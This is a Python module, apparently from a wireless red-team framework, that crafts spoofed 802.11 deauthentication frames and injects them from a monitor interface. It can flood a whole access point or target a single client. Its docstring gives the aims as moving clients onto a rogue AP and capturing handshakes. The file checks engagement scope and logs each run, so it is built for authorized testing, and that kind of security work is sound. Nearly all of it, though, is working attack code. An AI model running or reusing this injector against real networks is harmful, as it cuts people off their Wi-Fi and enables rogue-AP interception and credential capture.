# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""Deauthentication — a scope-gated red module.

It injects 802.11 deauthentication frames to knock clients off an access point:
a broadcast flood that clears a whole BSS, or a frame aimed at one client. It is
how you move a client onto a rogue AP, or shake a handshake loose for the capture
module. Like every transmitting module it is **scope-gated at the core** — the
BSSID (and the client, if one is named) must be in scope and the engagement must
be allowed to transmit — and every run is logged.

The native path is raw injection off a monitor interface (radio.py sets it up;
the frame is built here), the same path recon captures on. One deauth frame is a
spoof of the AP: source and BSSID are the target AP, the receiver is the client
(or broadcast).
"""
import struct
import threading
import time

from . import radio, sniff
from .module import Module, ModuleError, audit_wifi, register

BROADCAST = "ff:ff:ff:ff:ff:ff"
_BC = b"\xff" * 6
# a radiotap header with no fields (version 0, length 8): inject with defaults
_RADIOTAP = b"\x00\x00\x08\x00\x00\x00\x00\x00"
TXMON = "pomtx0"                # deauth's own monitor vif (distinct from recon's)


def _mac(s):
    """a MAC string to 6 bytes; raises ValueError if it is not one"""
    parts = s.split(":")
    if len(parts) != 6:
        raise ValueError(f"not a MAC: {s!r}")
    return bytes(int(p, 16) for p in parts)


@register
class Deauth(Module):
    NAME = "deauth"
    SIDE = "red"
    INTERFACES = ("audit",)
    TRANSMITS = True

    def __init__(self, core):
        super().__init__(core)
        self._bssid = None
        self._client = None             # None => a broadcast flood
        self._channel = 6
        self._count = 64                # frames to send; 0 => until stopped
        self._interval = 0.1            # seconds between frames
        self._reason = 7                # class-3-frame-from-nonassociated-STA
        self._iface = None
        self._mon = None
        self._thread = None
        self._stop = threading.Event()
        self._seq = 0
        self._sent = 0
        self._error = None

    def configure(self, bssid=None, client=None, channel=None, count=None,
                  interval=None, reason=None):
        if self.running():
            raise ModuleError("deauth: configure it before starting it")
        if bssid is not None:
            self._bssid = str(bssid).lower()
        if client is not None:
            self._client = str(client).lower() or None
        if channel is not None:
            self._channel = int(channel)
        if count is not None:
            self._count = int(count)
        if interval is not None:
            iv = float(interval)
            if iv <= 0:
                raise ModuleError("deauth: interval must be positive")
            self._interval = iv
        if reason is not None:
            self._reason = int(reason)

    def start(self):
        if self.running():
            return
        if not self._bssid:
            raise ModuleError("deauth: set a bssid first (configure bssid=...)")
        try:
            _mac(self._bssid)
            if self._client:
                _mac(self._client)
        except ValueError as e:
            raise ModuleError(f"deauth: {e}")
        # the scope gate, at the core, before any radio work: the BSSID (and the
        # client, if named) must be in scope.
        ok, why = self.core.authorize_transmit("bssid", self._bssid,
                                                module=self.NAME)
        if not ok:
            self._error = why
            raise ModuleError(f"deauth: refused — {why}")
        if self._client:
            ok, why = self.core.authorize_transmit("client", self._client,
                                                   module=self.NAME)
            if not ok:
                self._error = why
                raise ModuleError(f"deauth: refused — {why}")
        if not radio.available():
            raise ModuleError("deauth: iw/ip not found (cannot drive the radio)")
        iface = audit_wifi(self.core.state_dir)
        if not iface:
            raise ModuleError("deauth: no audit radio — give a Wi-Fi interface "
                              "the audit role first")
        try:
            self._mon = radio.monitor_up(iface, mon=TXMON)
            radio.set_channel(self._mon, self._channel)
        except OSError as e:
            raise ModuleError(f"deauth: {e}")
        self._iface, self._sent, self._error = iface, 0, None
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, daemon=True)
        self._thread.start()
        self.core.log_event(event="deauth.start", bssid=self._bssid,
                            client=self._client, channel=self._channel,
                            count=self._count)

    def stop(self):
        self._stop.set()
        t = self._thread
        if t is not None:
            t.join(timeout=self._interval * 2 + 2)
        self._thread = None
        self._teardown()                # in case the thread did not (error path)

    def running(self):
        return self._thread is not None and self._thread.is_alive()

    def status(self):
        return {"bssid": self._bssid, "client": self._client,
                "channel": self._channel, "count": self._count,
                "interval": self._interval, "reason": self._reason,
                "running": self.running(), "sent": self._sent,
                "iface": self._iface, "error": self._error}

    # --- internals -----------------------------------------------------

    def _frame(self):
        self._seq = (self._seq + 1) & 0xfff
        a1 = _BC if self._client is None else _mac(self._client)
        bssid = _mac(self._bssid)
        return (_RADIOTAP + struct.pack("<HH", 0x00c0, 0) + a1 + bssid + bssid +
                struct.pack("<H", self._seq << 4) + struct.pack("<H",
                                                                self._reason))

    def _run(self):
        try:
            sock = sniff.open_monitor(self._mon)
        except OSError as e:
            self._error = str(e)
            self._teardown()
            return
        n = 0
        try:
            while not self._stop.is_set():
                try:
                    sock.send(self._frame())
                except OSError as e:
                    self._error = str(e)
                    break
                self._sent += 1
                n += 1
                if self._count and n >= self._count:
                    break
                self._stop.wait(self._interval)
        finally:
            sock.close()
            self._teardown()
            self.core.log_event(event="deauth.done", bssid=self._bssid,
                                client=self._client, sent=self._sent)

    def _teardown(self):
        if self._mon is not None:
            radio.monitor_down(self._mon)
            self._mon = None
        if self._iface:
            radio.link_up(self._iface)
